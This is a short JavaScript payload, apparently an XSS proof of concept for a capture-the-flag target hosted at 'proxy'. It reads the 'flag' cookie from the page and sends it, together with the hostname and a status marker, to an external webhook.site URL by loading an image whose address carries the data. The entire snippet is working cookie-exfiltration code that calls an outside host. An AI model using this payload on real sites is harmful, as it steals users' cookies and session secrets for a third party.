(() => {
  if (location.hostname !== "proxy") return;

  const cookie = document.cookie
    .split("; ")
    .find(item => item.startsWith("flag="));

  const params = new URLSearchParams({
    status: "poc-executed",
    host: location.hostname,
    flag_present: String(Boolean(cookie))
  });

  if (cookie) {
    params.set("flag", cookie.substring(5));
  }

  const beacon = new Image();
  beacon.src =
    "https://webhook.site/f1c6610a-9a9d-45ac-9f87-7c954efc3c67?"
    + params.toString();
})();
